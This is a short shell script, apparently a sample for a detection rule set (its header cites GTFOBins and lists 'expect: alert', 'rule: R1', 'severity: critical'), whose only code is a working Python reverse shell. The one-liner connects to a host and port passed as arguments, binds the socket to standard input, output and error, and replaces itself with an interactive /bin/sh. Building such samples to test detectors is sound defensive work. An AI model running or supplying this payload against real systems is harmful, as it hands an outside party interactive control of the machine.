#!/bin/sh
# @file python-exec.sh
# @brief Python copies the connection over its own descriptors and becomes sh, with no new process.
# @author Santiago Caicedo
#
# source: GTFOBins, python, reverse shell
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import socket,os,sys;s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];os.execl("/bin/sh","sh","-i")' "$1" "$2"
